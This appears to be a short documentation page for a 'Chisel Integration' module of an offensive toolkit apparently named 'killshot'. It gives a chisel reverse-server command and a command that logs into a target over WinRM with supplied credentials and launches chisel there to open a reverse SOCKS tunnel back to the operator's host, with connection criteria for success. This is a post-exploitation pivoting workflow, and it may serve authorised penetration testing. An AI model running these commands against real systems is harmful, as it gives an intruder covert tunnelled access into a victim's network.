# Chisel Integration

> **Status — Built:** The module starts a detached native client and the validator checks the reverse-server connection. Current live target reachability is blocked.
**Command**

```bash
chisel server --reverse -p 8081
killshot winrm TARGET -u USER -p '[REDACTED]' -M chisel execute --set server=LHOST:8081 --set mode=R:socks
```

**Observed result**

```text
[required success evidence]
An ESTABLISHED target connection to LHOST:8081.
A launched process without that connection is classified as failed.
```

No route, VPN, DNS, firewall, or NetworkManager changes are performed by this workflow.
